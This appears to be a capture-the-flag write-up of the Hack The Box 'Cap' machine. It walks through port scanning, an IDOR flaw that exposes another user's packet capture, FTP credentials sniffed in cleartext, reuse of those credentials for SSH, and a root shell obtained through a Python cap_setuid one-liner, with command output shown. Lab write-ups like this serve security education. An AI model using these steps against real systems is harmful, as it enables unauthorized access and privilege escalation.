---
title: "HTB Cap Writeup | Prom3thean"
description: "A Hack The Box Cap walkthrough covering IDOR exploitation, FTP packet analysis, credential discovery, and Linux privilege escalation."
head:
  - - meta
    - property: og:type
      content: article
  - - meta
    - property: og:site_name
      content: Prom3thean
  - - meta
    - property: og:title
      content: "HTB Cap Writeup | Prom3thean"
  - - meta
    - property: og:description
      content: "A walkthrough covering IDOR, FTP packet analysis, credential discovery, and Linux privilege escalation."
---

# Cap - HTB

> Cap is a easy difficulty linux box hosting a security dashboard website. 
> 
> It starts with a simple IDOR vulnerability on the security dashboard and there we can download a network capture of another user. By analysing the network capture using wireshark we can identify a ftp credentials. And we can use that credentials to log in to ssh as nathan user. 
> 
> From there we can abuse `cap_setuid` capability of python binary to get a shell as root


---

## Recon

### Port scanning
Let's first run a port scan using `nmap` to identify what services are running on the target.I have used `-sV` flag for service version scan and `-sC` flag for default scripts to run.

```bash
nmap -sC -sV 10.129.74.107
Starting Nmap 7.92 ( https://nmap.org ) at 2026-11-28 11:55 EST
Nmap scan report for 10.129.74.107
Host is up (0.070s latency).
Not shown: 997 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 fa:80:a9:b2:ca:3b:88:69:a4:28:9e:39:0d:27:d5:75 (RSA)
|   256 96:d8:f8:e3:e8:f7:71:36:c5:49:d5:9d:b6:a4:c9:0c (ECDSA)
|_  256 3f:d0:ff:91:eb:3b:f6:e1:9f:2e:8d:de:b3:de:b2:18 (ED25519)
80/tcp open  http    gunicorn
| fingerprint-strings: 
|   FourOhFourRequest: 
|     HTTP/1.0 404 NOT FOUND
|     Server: gunicorn
|     Date: Sat, 28 Nov 2026 16:54:39 GMT
|     Connection: close
|     Content-Type: text/html; charset=utf-8
|     Content-Length: 232
|     <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
|     <title>404 Not Found</title>
|     <h1>Not Found</h1>
|     <p>The requested URL was not found on the server. If you entered the URL manually please 
<SNIP>
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 146.41 seconds

```

Here we can see port `21 (FTP)`,  `22 (SSH)`, `80 (HTTP)` are open.Lets first look and what is running on port 80.

![](assets/cap/image-01.png)

It is a some kind of security dashboard and we have logged as user `nathan` by default. This dashboard provide a network capture pcap file to download , and a `ifconfig` command output and `netstat -antupoe` command output .

![](assets/cap/image-02.png)

I downloaded the pcap file and open it using wireshark but it is empty.but can you see the url . what if we changed `/data/1` that number to something else

![](assets/cap/image-03.png)

when we change it to 0 it lets us download a another network capture. Let's download and analyse that using wireshark.

![](assets/cap/image-04.png)

We can see some `FTP` traffic there . We can right click one of ftp packet and follow it's  TCP stream.


![](assets/cap/image-05.png)

We can see nathan using logged to ftp using his password .Because the ftp traffic in uncrypted we can see his password in clear text.Lets try that credentials on ftp


```bash
ftp 10.129.74.107
Connected to 10.129.74.107 (10.129.74.107).
220 (vsFTPd 3.0.3)
Name (10.129.74.107:elliot): nathan
331 Please specify the password.
Password:

230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> 
ftp> ls
227 Entering Passive Mode (10,129,74,107,90,91).
150 Here comes the directory listing.
-r--------    1 1001     1001           33 Nov 28 16:49 user.txt
226 Directory send OK.
ftp> get user.txt
local: user.txt remote: user.txt
227 Entering Passive Mode (10,129,74,107,217,89).
150 Opening BINARY mode data connection for user.txt (33 bytes).
226 Transfer complete.
33 bytes received in 0.000107 secs (308.41 Kbytes/sec)
ftp> bye
221 Goodbye.
```

We can get user flag from ftp . I tried same credentials to ssh and it worked

```bash
ssh nathan@10.129.74.107
The authenticity of host '10.129.74.107 (10.129.74.107)' can't be established.
ED25519 key fingerprint is: SHA256:UDhIJpylePItP3qjtVVU+GnSyAZSr+mZKHzRoKcmLUI
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.74.107' (ED25519) to the list of known hosts.
nathan@10.129.74.107's password: 
Welcome to Ubuntu 20.04.2 LTS (GNU/Linux 5.4.0-80-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Sat Nov 28 17:17:39 UTC 2026

  System load:           0.0
  Usage of /:            36.7% of 8.73GB
  Memory usage:          21%
  Swap usage:            0%
  Processes:             224
  Users logged in:       0
  IPv4 address for eth0: 10.129.74.107
  IPv6 address for eth0: dead:beef::250:56ff:feb9:db83

  => There is 1 zombie process.

 * Super-optimized for small spaces - read how we shrank the memory
   footprint of MicroK8s to make it the smallest full K8s around.

   https://ubuntu.com/blog/microk8s-memory-optimisation

63 updates can be applied immediately.
42 of these updates are standard security updates.
To see these additional updates run: apt list --upgradable


The list of available updates is more than a week old.
To check for new updates run: sudo apt update

Last login: Thu May 27 11:21:27 2021 from 10.10.14.7
nathan@cap:~$ 
```

---

# Privilege Escalation

Lets do some basic enumeration on the system.

```bash
sudo -l
[sudo] password for nathan: 
Sorry, user nathan may not run sudo on cap.
```

```bash
ind / -perm -4000 -type f 2>/dev/null 
/usr/bin/umount
/usr/bin/newgrp
/usr/bin/pkexec
/usr/bin/mount
/usr/bin/gpasswd
/usr/bin/passwd
/usr/bin/chfn
/usr/bin/sudo
/usr/bin/at
/usr/bin/chsh
/usr/bin/su
/usr/bin/fusermount
/usr/lib/policykit-1/polkit-agent-helper-1
<SNIP>
```


We have no sudo privileges .In addition there is no exploitable SUID binaries.Lets hunt for capabilities.


```bash
getcap / -r 2>/dev/null 
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
/usr/bin/ping = cap_net_raw+ep
/usr/bin/traceroute6.iputils = cap_net_raw+ep
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper = cap_net_bind_service,cap_net_admin+ep
```

And interestingly python have `cap_setuid` capability.We can abuse that to gain a elevated shell as root. [GTFOBins](https://gtfobins.org) is a great resource for find how to abuse `SUDO` privileges , `SUID` binaries and capabilities.

![](assets/cap/image-06.png)


```bash
nathan@cap:~$ python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
root@cap:~# id
uid=0(root) gid=1001(nathan) groups=1001(nathan)
```

We are root now.now we can read the root flag

```bash
root@cap:~# cd /root
root@cap:/root# ls
root.txt  snap
root@cap:/root# cat root.txt 
<REDACTED>
```